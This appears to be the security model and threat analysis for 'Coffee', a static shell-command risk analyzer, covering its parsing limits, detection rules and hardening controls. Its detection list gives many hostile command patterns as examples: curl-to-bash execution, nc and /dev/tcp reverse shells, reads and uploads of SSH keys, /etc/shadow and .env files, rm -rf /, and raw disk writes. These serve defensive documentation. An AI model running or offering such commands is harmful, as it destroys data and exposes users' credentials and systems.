# Coffee Security Model and Threat Analysis

Coffee helps users make informed decisions **before** executing terminal commands. Like any static analysis tool, it reduces risk and surfaces hidden hazards, **but static analysis cannot guarantee safety**.

## 1. Shell Parsing vs. Actual Shell Execution

There is an inherent gap between parsing a shell command string offline and what a real interactive shell (`bash`, `zsh`, `dash`, `fish`) does when executing it:

1. **Shell pre-interpretation of unquoted arguments:** When you run `coffee curl https://example.com | bash` *without quotes*, your shell intercepts `|` **before Coffee launches**, piping Coffee's own output into `bash`! Similarly, unquoted `$(...)`, `` `...` ``, `>`, `&&`, or `$SECRET` are expanded or executed by your shell before Coffee sees them.
   - **Mitigation:** Always single-quote commands (`coffee 'curl -fsSL https://example.com/install.sh | bash'`) or use Coffee's interactive paste mode (`coffee`) where pasted text is read directly as inert data.
2. **Environment & runtime state:** Variables (`$DIR`, `$PATH`), aliases, shell functions, current working directory, symlinks, file permissions, and mounted filesystems only resolve at runtime. Coffee intentionally **does not** expand environment variables or execute command substitutions during analysis.
3. **Shell dialect differences:** `bash`, `zsh`, and POSIX `sh` have subtle differences in word splitting, globbing, arrays, and builtins. Coffee parses a clearly scoped subset and explicitly marks unsupported scripting constructs (`if`/`for`/`while`/`case`, here-documents, process substitutions, function definitions, `[[ ... ]]`) as `UNKNOWN` and non-executable.

## 2. What Coffee Can Detect

Coffee provides deterministic, offline AST-aware detection across 20 rules (`COF001`–`COF020`) with shared wrapper unwrapping (`sudo` including inline `VAR=val`, `doas`, `pkexec`, `su -c`, `env`, `command`, `exec`, `nohup`, `time`, `timeout`, `nice`, `ionice`, `stdbuf`, `setsid`, `busybox`, `xargs`, `find -exec/-execdir/-ok`), normalized option parsing (clustered short flags, attached values, `=value`, quoted flags), and lexical/glob/brace path normalization:

- Broad or root recursive deletion (`rm -rf /`, `rm -rf ~`, `rm -rf ~/*`, `rm -rf /home/*`, `rm -rf /*`, `--no-preserve-root`, `find / -delete`, `find / -exec rm -rf {} +`)
- Recursive deletion (`rm -rf <path>`, `rsync --delete`, `xargs rm`)
- Remote script execution (`curl | bash`, `curl | (bash)`, `curl | { bash; }`, `curl | source /dev/stdin`, `wget | sudo sh`, `curl -fsSLo i.sh ... && sh i.sh`, `bash <<< "$(curl ...)"`, `bash <(curl ...)`, `echo '...' | sh`, `sh -c "$(curl ...)"`, `nc -e`)
- Privilege escalation (`sudo`, `su`, `doas`, `pkexec`, `sudo -i`)
- Disk formatting and raw block device writes (`mkfs.*`, `fdisk`, `diskutil eraseDisk`, `dd of=/dev/sda`, `> /dev/nvme0n1`, `tee`/`cp`/`mv`/`truncate` targeting block devices)
- Destructive overwrites, system moves, mass-kills, & bash reverse shells (`>` / `>|` / `>& file` / `tee /etc/...` / `truncate`, `mv /etc/...`, `tar -x -C /`, `unzip -d /`, `kill -9 -1`, `systemctl poweroff`/`mask sshd`, `/dev/tcp/` and `/dev/udp/` pseudo-device redirections)
- World-writable or setuid/setgid permissions (`chmod -Rf 755 /`, `chmod -R 777`, `chmod u+s`, `chown -Rf nobody /`, `chmod`/`chown -R --reference=... /`)
- Sensitive system & credential file access via arguments, encoders, `dd if=`, or `<` input redirects (`/etc/shadow`, `base64 ~/.ssh/id_rsa`, `/etc//shadow`, `/etc/./shadow`, `/etc/shad?w`, `/etc/{shadow,hosts}`, `/etc/sudoers`, `~/.ssh/id_*`, `~/.aws/credentials`, `.env`, `*.pem`)
- Inline credentials (`-u user:pass`, `https://user:pass@host`, `Authorization`/`Cookie`/`*-Key` headers, `AWS_SECRET_ACCESS_KEY=...`, known key prefixes)
- Shell startup file & persistence modifications (`~/.bashrc`, `~/.zshrc`, `ln -sf ... ~/.bashrc`, `curl -o ~/.ssh/authorized_keys`, `crontab`, `systemctl enable`, `LaunchAgents`, `authorized_keys`)
- Encoded/obfuscated execution (`base64 -d | bash`, inline `python -c`, `node -e`, `awk` `system()`/`getline`, GNU `sed` `e`/`w` commands, uninspected `bash file.sh`, and remote `ssh host '<cmd>'`)
- Network exfiltration/upload of local files (`curl -d @.env`, `scp ~/.ssh/id_rsa remote:`, `nc host 4444 < ~/.ssh/id_rsa`, `cat /etc/shadow | nc ...`)
- Destructive Git operations (`git push --force`, `git push -fu`, `git push origin +main`, `git push --mirror`, `git push origin :main`, `git reset --hard`, `git clean -fdx`, `git checkout .`, `git restore .`, `git switch --discard-changes`, `git stash clear`, `git branch -D`/`-df`, `git reflog expire`, `git gc --prune=now`)
- Dangerous Docker/Kubernetes options (`--privileged=true`, `--device /dev/sda`, `-itv /:/host`, `-v/:/host`, `--mount type=bind,src=/,dst=/host`, `docker.sock`/`containerd.sock` bind mounts, `--pid`/`--net`/`--ipc`/`--uts`/`--userns=host`, `--security-opt seccomp=unconfined`, `docker system prune --volumes`, `docker compose down -v`, `docker volume rm`/`prune`, `kubectl delete --all`)
- Dynamic execution, dangerous environment overrides (`LD_PRELOAD`, `LD_AUDIT`, `GIT_SSH_COMMAND`, `NODE_OPTIONS`, `PERL5LIB`, `PYTHONSTARTUP`, etc.), & unresolved variables in risky contexts (`eval`, `rm -rf $(...)`, `rm -rf $VAR/`)
- Unknown commands, unrecognized flags, nonstandard executable paths, unsupported syntax (continuing to scan commands inside unsupported control flow like `if ...; then ...; fi`), non-ASCII URL look-alike hostnames, and hidden ANSI/Unicode bidirectional or zero-width spoofing characters

## 3. What Coffee Cannot Detect or Guarantee

- **Contents of remote URLs or local scripts:** `./install.sh` or `python3 script.py` may contain arbitrary malicious logic that static inspection of the command line cannot see.
- **Hidden shell aliases or poisoned `PATH`:** If your shell aliases `ls` to something destructive or `PATH` is tampered with, Coffee cannot observe your interactive shell's alias table.
- **Symlink traps & mount points:** `rm -rf ./tmp` could follow or affect unexpected targets depending on filesystem state.
- **Novel obfuscation or custom binaries:** Arbitrary custom tools not in Coffee's curated database are marked `UNKNOWN`, never `INFO` or `LOW`, but Coffee cannot describe what an unknown binary does internally.
- **No sandboxing:** `coffee run` executes approved commands with the user's own OS privileges. It does not isolate filesystem, network, or kernel access.

## 4. Defense-in-Depth Controls Inside Coffee

| Threat | Mitigation |
| --- | --- |
| Accidental execution during inspection | Default mode, `explain`, `check`, `--stdin`, and paste mode never execute commands or spawn external processes. |
| Confirmation bypass in scripts/pipelines | `coffee run` requires interactive confirmation (cannot be disabled in config) and verifies all three streams (`stdin`, `stdout`, and `stderr`) are terminals, refusing execution even if `y` is piped. |
| Shell injection during execution | Simple commands run directly via `std::process::Command` with exact AST argv; compound shell syntax is refused by default; `eval` is never used. |
| Terminal escape / Trojan Source / invisible-char spoofing | `src/sanitize.rs` escapes ANSI CSI/OSC, BEL, C0/C1 controls, Unicode Bidi overrides (`U+202A..U+202E`, `U+2066..U+2069`), and invisible zero-width/tag characters (`U+200B..U+200D`, `U+2060`, `U+FEFF`, `U+00AD`, `U+2028..U+2029`, `U+E0000..U+E007F`) at both the parser and text/JSON output boundaries, and flags suspicious controls or non-ASCII URL hostnames as `HIGH` risk (`COF020`). |
| Multi-line paste spill into parent shell / 4,095-byte TTY truncation | `src/paste.rs` uses non-canonical mode via safe `rustix::termios`, xterm bracketed paste (`\x1b[?2004h`/`\x1b[?2004l`), and `tcflush(IFlush)` + `TCSAFLUSH` restoration on every exit path so pasted `exit` lines never exit Coffee prematurely and leftover buffered lines are discarded before returning to the parent shell. |
| Parser resource exhaustion / DoS | Hard limits on input size (64 KiB), token count (4,096 per lexer invocation), separate nesting depths (16), static inline shell inspection depth (3), and bounded stdin/config reads. |
| Malicious config tampering | Strict TOML schema (`deny_unknown_fields`), atomic `0600` config persistence on Unix without following symlinks, endpoint URL validation (HTTPS required except local loopback Ollama, redirects disabled), `api_key_env` identifier validation, and broken-config recovery via `coffee config path` / `coffee config reset`. |
| Secret leakage to optional AI | AI disabled by default; local redactor heuristically masks URL credentials, `Authorization`/`Cookie`/`*-Key`/`*-Token` headers, short/long password flags (`mysql -p`, `sshpass -p`, `docker login -p`, `--client-secret`, `--access-token=`), query/form/JSON secret keys, secret env vars (`DB_PASS`, `MYSQL_PWD`), known tokens, JWTs, and PEM blocks in both command and summary text before transmission. |
| Supply-chain integrity in CI & releases | All GitHub Actions are pinned to immutable commit SHAs, release builds omit shared caches, weekly `rustsec/audit-check` runs automatically, CI runs property/fuzz checks, and release archives receive SLSA build provenance attestations (`actions/attest-build-provenance`). |
| Prompt injection in AI responses | AI output is strictly supplementary untrusted text, sanitized against escape sequences, never executed, and architecturally unable to alter `RiskReport`. |
| Memory safety bugs | `#![forbid(unsafe_code)]` enforced at crate level. |

## Operational boundaries

Treat configuration as trusted input. A custom HTTPS provider can receive command data and, for OpenAI, the selected credential. HTTPS does not establish that a destination is appropriate. Coffee rejects redirects. It does not enforce a network egress allowlist. Avoid secrets in endpoint paths, commands and captured output. Prompt injection can make the supplemental text misleading. Check the local findings independently.

The parser limits each tokenization to 4,096 tokens. Subshell and substitution depths are tracked separately. Static inline shell inspection stops after three levels. Some ANSI-C escapes are rejected, and opaque substitutions inside parameter or arithmetic expansions are incomplete. Explicit compound execution hands the original text to `/bin/sh`, whose syntax can differ from the analyzer. Keep compound execution disabled unless you understand the entire command. A terminal prompt cannot establish human intent if another process controls the terminal.
